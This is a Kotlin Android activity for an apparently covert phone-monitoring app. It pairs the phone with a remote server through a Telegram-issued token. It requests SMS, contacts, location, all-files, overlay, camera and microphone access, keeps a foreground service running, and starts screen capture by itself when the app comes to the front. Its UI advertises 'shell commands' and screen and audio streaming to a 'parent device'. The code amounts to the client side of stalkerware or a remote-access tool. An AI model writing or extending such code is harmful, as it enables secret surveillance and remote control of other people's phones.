package com.vynora.monitor

import android.Manifest
import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.util.Log
import android.view.View
import android.view.inputmethod.EditorInfo
import android.widget.EditText
import android.widget.ImageView
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.google.android.material.button.MaterialButton
import com.google.android.material.card.MaterialCardView
import com.google.android.material.textview.MaterialTextView
import com.journeyapps.barcodescanner.ScanContract
import com.journeyapps.barcodescanner.ScanOptions
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private val API_BASE = "https://vynora-shadow.vercel.app"
    private var deviceId: String? = null

    private lateinit var cardStatus: MaterialCardView
    private lateinit var imgStatusIcon: ImageView
    private lateinit var tvStatusTitle: MaterialTextView
    private lateinit var tvStatusDesc: MaterialTextView
    private lateinit var tvStatusPill: TextView
    private lateinit var btnGrantPermissions: MaterialButton
    private lateinit var btnStartScreenShare: MaterialButton
    private lateinit var etManualCode: EditText
    private lateinit var btnManualConnect: MaterialButton

    private var pendingScreenCaptureAfterPermission = false
    private var hasAutoTriggeredThisSession = false

    private val httpClient = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    private val barcodeLauncher = registerForActivityResult(ScanContract()) { result ->
        val contents = result.contents
        if (contents.isNullOrBlank()) {
            Toast.makeText(this, "Scan cancelled", Toast.LENGTH_SHORT).show()
            return@registerForActivityResult
        }
        handleScanResult(contents)
    }

    private val requestPermissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) { permissions ->
            val denied = permissions.filterValues { !it }.keys
            if (denied.isEmpty()) {
                Toast.makeText(this, "Permissions granted", Toast.LENGTH_SHORT).show()
            } else {
                Toast.makeText(
                    this,
                    "Some permissions were denied — monitoring may not work fully",
                    Toast.LENGTH_LONG
                ).show()
            }
            checkHiddenPermissions()

            // ⭐ Start base service setelah permission request (apapun hasilnya)
            if (deviceId != null && !isServiceRunning()) {
                startBaseService()
            }

            if (pendingScreenCaptureAfterPermission && deviceId != null) {
                pendingScreenCaptureAfterPermission = false
                if (hasCameraPermission() && hasMicPermission()) {
                    launchScreenCapture()
                } else {
                    Toast.makeText(
                        this,
                        "Camera and microphone permissions are required for audio/video streaming",
                        Toast.LENGTH_LONG
                    ).show()
                    updateUIState("paired")
                }
            }
        }

    private val screenCaptureLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                val serviceIntent = Intent(this, ScreenShareService::class.java).apply {
                    putExtra("DEVICE_ID", deviceId)
                    putExtra("DATA", result.data)
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
                Toast.makeText(this, "Screen sharing started", Toast.LENGTH_SHORT).show()
                updateUIState("active")
            } else {
                Toast.makeText(
                    this,
                    "Screen sharing permission denied — device remains ONLINE with camera mode. Tap 'Start Screen Sharing' to try again",
                    Toast.LENGTH_LONG
                ).show()
                updateUIState("paired")
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        cardStatus = findViewById(R.id.card_status)
        imgStatusIcon = findViewById(R.id.img_status_icon)
        tvStatusTitle = findViewById(R.id.tv_status_title)
        tvStatusDesc = findViewById(R.id.tv_status_desc)
        tvStatusPill = findViewById(R.id.tv_status_pill)
        btnGrantPermissions = findViewById(R.id.btn_permission)
        btnStartScreenShare = findViewById(R.id.btn_start_share)
        etManualCode = findViewById(R.id.et_manual_code)
        btnManualConnect = findViewById(R.id.btn_manual_connect)

        val prefs = getSharedPreferences("vynora_prefs", Context.MODE_PRIVATE)
        deviceId = prefs.getString("device_id", null)

        findViewById<MaterialButton>(R.id.btn_start_background)?.visibility = View.GONE

        updateUIState(if (deviceId != null) "paired" else "unpaired")

        btnGrantPermissions.setOnClickListener { requestAllPermissions() }

        findViewById<MaterialButton>(R.id.btn_scan).setOnClickListener {
            val options = ScanOptions().apply {
                setDesiredBarcodeFormats(ScanOptions.QR_CODE)
                setPrompt("Point the camera at the QR code")
                setBeepEnabled(false)
                setOrientationLocked(true)
            }
            barcodeLauncher.launch(options)
        }

        btnManualConnect.setOnClickListener {
            handleManualCode(etManualCode.text?.toString().orEmpty())
        }

        etManualCode.setOnEditorActionListener { _, actionId, _ ->
            if (actionId == EditorInfo.IME_ACTION_DONE) {
                handleManualCode(etManualCode.text?.toString().orEmpty())
                true
            } else {
                false
            }
        }

        btnStartScreenShare.setOnClickListener {
            if (deviceId == null) {
                Toast.makeText(this, "Please pair the device first", Toast.LENGTH_LONG).show()
                return@setOnClickListener
            }
            if (!isServiceRunning()) startBaseService()

            if (!hasCameraPermission() || !hasMicPermission()) {
                pendingScreenCaptureAfterPermission = true
                requestAllPermissions()
                return@setOnClickListener
            }
            launchScreenCapture()
        }
    }

    override fun onResume() {
        super.onResume()

        // ⭐ FIX: Sinyal APP_FOREGROUND ke service
        // Tujuan:
        // 1. Kalau service sudah jalan (dari BootReceiver dengan DATA_SYNC type),
        //    upgrade FGS type ke CAMERA + MICROPHONE (diizinkan karena app foreground)
        //    → camera mulai bisa diakses
        // 2. Kalau service belum jalan, start fresh
        // 3. Kalau WebRTC sudah ada tapi tidak aktif, force reconnect
        if (deviceId != null) {
            if (isServiceRunning()) {
                try {
                    val intent = Intent(this, ScreenShareService::class.java).apply {
                        action = ScreenShareService.ACTION_APP_FOREGROUND
                    }
                    // startService dari foreground → aman di Android 8+
                    startService(intent)
                    Log.d("MainActivity", "Sent APP_FOREGROUND signal to service")
                } catch (e: Exception) {
                    Log.e("MainActivity", "Failed to send foreground signal: ${e.message}")
                }
            } else {
                // Service belum jalan (setelah reboot, atau habis force-stop)
                startBaseService()
            }
        }

        // Auto-trigger screen capture kalau belum
        if (!hasAutoTriggeredThisSession && deviceId != null && isServiceRunning()) {
            if (hasCameraPermission() && hasMicPermission()) {
                launchScreenCapture()
            }
        }
    }

    private fun requestAllPermissions() {
        val perms = mutableListOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        requestPermissionLauncher.launch(perms.toTypedArray())
    }

    private fun hasCameraPermission(): Boolean =
        ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) ==
                PackageManager.PERMISSION_GRANTED

    private fun hasMicPermission(): Boolean =
        ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO) ==
                PackageManager.PERMISSION_GRANTED

    private fun checkHiddenPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            if (!Environment.isExternalStorageManager()) {
                Toast.makeText(
                    this,
                    "Step 1: Please allow 'All files access'",
                    Toast.LENGTH_LONG
                ).show()
                val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                intent.data = Uri.parse("package:$packageName")
                startActivity(intent)
                return
            }
        }
        if (!Settings.canDrawOverlays(this)) {
            Toast.makeText(
                this,
                "Step 2: Please allow 'Display over other apps'",
                Toast.LENGTH_LONG
            ).show()
            val intent = Intent(
                Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:$packageName")
            )
            startActivity(intent)
        }
    }

    @Suppress("DEPRECATION")
    private fun isServiceRunning(): Boolean {
        val prefs = getSharedPreferences("vynora_prefs", Context.MODE_PRIVATE)
        val flag = prefs.getBoolean("service_running", false)
        if (!flag) return false
        return try {
            val manager = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            manager.getRunningServices(Int.MAX_VALUE).any {
                it.service.className == ScreenShareService::class.java.name
            }
        } catch (_: Exception) {
            flag
        }
    }

    private fun launchScreenCapture() {
        hasAutoTriggeredThisSession = true
        try {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            screenCaptureLauncher.launch(mpm.createScreenCaptureIntent())
        } catch (e: Exception) {
            Log.e("MainActivity", "Failed to launch screen capture", e)
            Toast.makeText(
                this,
                "Failed to start screen sharing: ${e.message}",
                Toast.LENGTH_LONG
            ).show()
        }
    }

    private fun updateUIState(state: String) {
        runOnUiThread {
            when (state) {
                "unpaired" -> {
                    cardStatus.setCardBackgroundColor(ContextCompat.getColor(this, R.color.status_red_bg))
                    cardStatus.strokeColor = ContextCompat.getColor(this, R.color.neon_red)
                    imgStatusIcon.setColorFilter(ContextCompat.getColor(this, R.color.neon_red))
                    tvStatusTitle.text = "Not Connected"
                    tvStatusTitle.setTextColor(ContextCompat.getColor(this, R.color.neon_red))
                    tvStatusDesc.text = "Scan the QR code from Telegram to begin"
                    tvStatusPill.visibility = View.GONE
                    btnStartScreenShare.isEnabled = false
                }
                "paired" -> {
                    cardStatus.setCardBackgroundColor(ContextCompat.getColor(this, R.color.status_blue_bg))
                    cardStatus.strokeColor = ContextCompat.getColor(this, R.color.neon_blue)
                    imgStatusIcon.setColorFilter(ContextCompat.getColor(this, R.color.neon_blue))
                    tvStatusTitle.text = "Ready"
                    tvStatusTitle.setTextColor(ContextCompat.getColor(this, R.color.text_main))
                    tvStatusDesc.text = "Device online. Camera + shell commands ready. Tap 'Start Screen Sharing' for screen stream."
                    tvStatusPill.visibility = View.GONE
                    btnStartScreenShare.isEnabled = true
                }
                "active" -> {
                    cardStatus.setCardBackgroundColor(ContextCompat.getColor(this, R.color.status_green_bg))
                    cardStatus.strokeColor = ContextCompat.getColor(this, R.color.neon_green)
                    imgStatusIcon.setColorFilter(ContextCompat.getColor(this, R.color.neon_green))
                    tvStatusTitle.text = "Monitoring Active"
                    tvStatusTitle.setTextColor(ContextCompat.getColor(this, R.color.text_main))
                    tvStatusDesc.text = "Screen and audio are being shared with the parent device"
                    tvStatusPill.visibility = View.VISIBLE
                    tvStatusPill.text = "● Online"
                    btnStartScreenShare.isEnabled = false
                }
            }
        }
    }

    private fun handleScanResult(url: String) {
        try {
            val token = Uri.parse(url).getQueryParameter("token")
            if (token.isNullOrBlank()) {
                Toast.makeText(this, "QR code does not contain a token", Toast.LENGTH_LONG).show()
                return
            }
            tvStatusTitle.text = "Connecting..."
            tvStatusDesc.text = "Validating pairing token..."
            pairWithServer(token)
        } catch (e: Exception) {
            Toast.makeText(this, "Invalid QR code format", Toast.LENGTH_SHORT).show()
        }
    }

    private fun extractToken(rawInput: String): String? {
        val input = rawInput.trim()
        if (input.isEmpty()) return null
        val tokenPattern = Regex("""[?&]token=([A-Za-z0-9_-]+)""", RegexOption.IGNORE_CASE)
        tokenPattern.find(input)?.let { match -> return match.groupValues[1] }
        val hasWhitespace = input.any { it.isWhitespace() }
        if (!hasWhitespace && input.matches(Regex("""[A-Za-z0-9_-]+"""))) {
            return input
        }
        return null
    }

    private fun handleManualCode(rawInput: String) {
        if (rawInput.isBlank()) {
            Toast.makeText(
                this,
                "Please paste the link or enter the code first",
                Toast.LENGTH_SHORT
            ).show()
            return
        }
        val token = extractToken(rawInput)
        if (token.isNullOrBlank()) {
            Toast.makeText(
                this,
                "Unrecognized format. Paste the full link from Telegram or the 8-character code.",
                Toast.LENGTH_LONG
            ).show()
            return
        }
        tvStatusTitle.text = "Connecting..."
        tvStatusDesc.text = "Validating pairing code..."
        btnManualConnect.isEnabled = false
        pairWithServer(token)
    }

    private fun getDeviceDisplayName(): String {
        val settingsName = try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N_MR1) {
                Settings.Global.getString(contentResolver, Settings.Global.DEVICE_NAME)
            } else null
        } catch (_: Exception) { null }

        val manufacturer = Build.MANUFACTURER.replaceFirstChar { it.uppercase() }

        if (!settingsName.isNullOrBlank()) {
            val trimmed = settingsName.trim()
            if (!trimmed.lowercase().contains(manufacturer.lowercase())) {
                return "$manufacturer $trimmed"
            }
            return trimmed
        }
        return "$manufacturer ${Build.MODEL}"
    }

    private fun pairWithServer(token: String) {
        val deviceDisplayName = getDeviceDisplayName()
        val json = JSONObject().apply {
            put("name", deviceDisplayName)
            put("browser", "Native App (${Build.MODEL})")
        }
        val body = json.toString().toRequestBody(JSON_MEDIA)
        val request = Request.Builder()
            .url("$API_BASE/api/pair/confirm?token=$token")
            .post(body)
            .build()

        httpClient.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                runOnUiThread {
                    Toast.makeText(this@MainActivity, "Failed to connect to server", Toast.LENGTH_SHORT).show()
                    btnManualConnect.isEnabled = true
                    updateUIState(if (deviceId != null) "paired" else "unpaired")
                }
            }

            override fun onResponse(call: Call, response: Response) {
                response.use { resp ->
                    if (resp.isSuccessful) {
                        val bodyStr = resp.body?.string()
                        if (bodyStr.isNullOrBlank()) {
                            runOnUiThread {
                                Toast.makeText(this@MainActivity, "Empty server response", Toast.LENGTH_SHORT).show()
                                btnManualConnect.isEnabled = true
                                updateUIState(if (deviceId != null) "paired" else "unpaired")
                            }
                            return
                        }
                        try {
                            deviceId = JSONObject(bodyStr).getString("device_id")
                            getSharedPreferences("vynora_prefs", Context.MODE_PRIVATE)
                                .edit()
                                .putString("device_id", deviceId)
                                .apply()

                            runOnUiThread {
                                Toast.makeText(this@MainActivity, "Pairing successful", Toast.LENGTH_SHORT).show()
                                etManualCode.text?.clear()
                                btnManualConnect.isEnabled = true
                                updateUIState("paired")
                                autoStartScreenShareAfterPairing()
                            }
                        } catch (e: Exception) {
                            runOnUiThread {
                                Toast.makeText(this@MainActivity, "Invalid response", Toast.LENGTH_SHORT).show()
                                btnManualConnect.isEnabled = true
                                updateUIState(if (deviceId != null) "paired" else "unpaired")
                            }
                        }
                    } else {
                        runOnUiThread {
                            Toast.makeText(
                                this@MainActivity,
                                "Invalid or expired code (>10 minutes)",
                                Toast.LENGTH_LONG
                            ).show()
                            btnManualConnect.isEnabled = true
                            updateUIState(if (deviceId != null) "paired" else "unpaired")
                        }
                    }
                }
            }
        })
    }

    private fun autoStartScreenShareAfterPairing() {
        // Step 1: SELALU start base service → device langsung ONLINE
        startBaseService()

        // Step 2: Request permissions kalau belum lengkap
        if (!hasCameraPermission() || !hasMicPermission()) {
            pendingScreenCaptureAfterPermission = true
            requestAllPermissions()
            return
        }

        // Step 3: Coba minta screen share (opsional — user boleh tolak)
        launchScreenCapture()
    }

    private fun startBaseService() {
        if (deviceId == null) {
            Log.w("MainActivity", "startBaseService: deviceId null, abort")
            return
        }
        val serviceIntent = Intent(this, ScreenShareService::class.java).apply {
            putExtra("DEVICE_ID", deviceId)
        }
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
            Log.d("MainActivity", "Base service started")
        } catch (e: Exception) {
            Log.e("MainActivity", "Failed to start base service: ${e.message}", e)
            Toast.makeText(
                this,
                "Failed to start monitoring service: ${e.message}",
                Toast.LENGTH_LONG
            ).show()
        }
    }

    companion object {
        private val JSON_MEDIA = "application/json".toMediaType()
    }
}
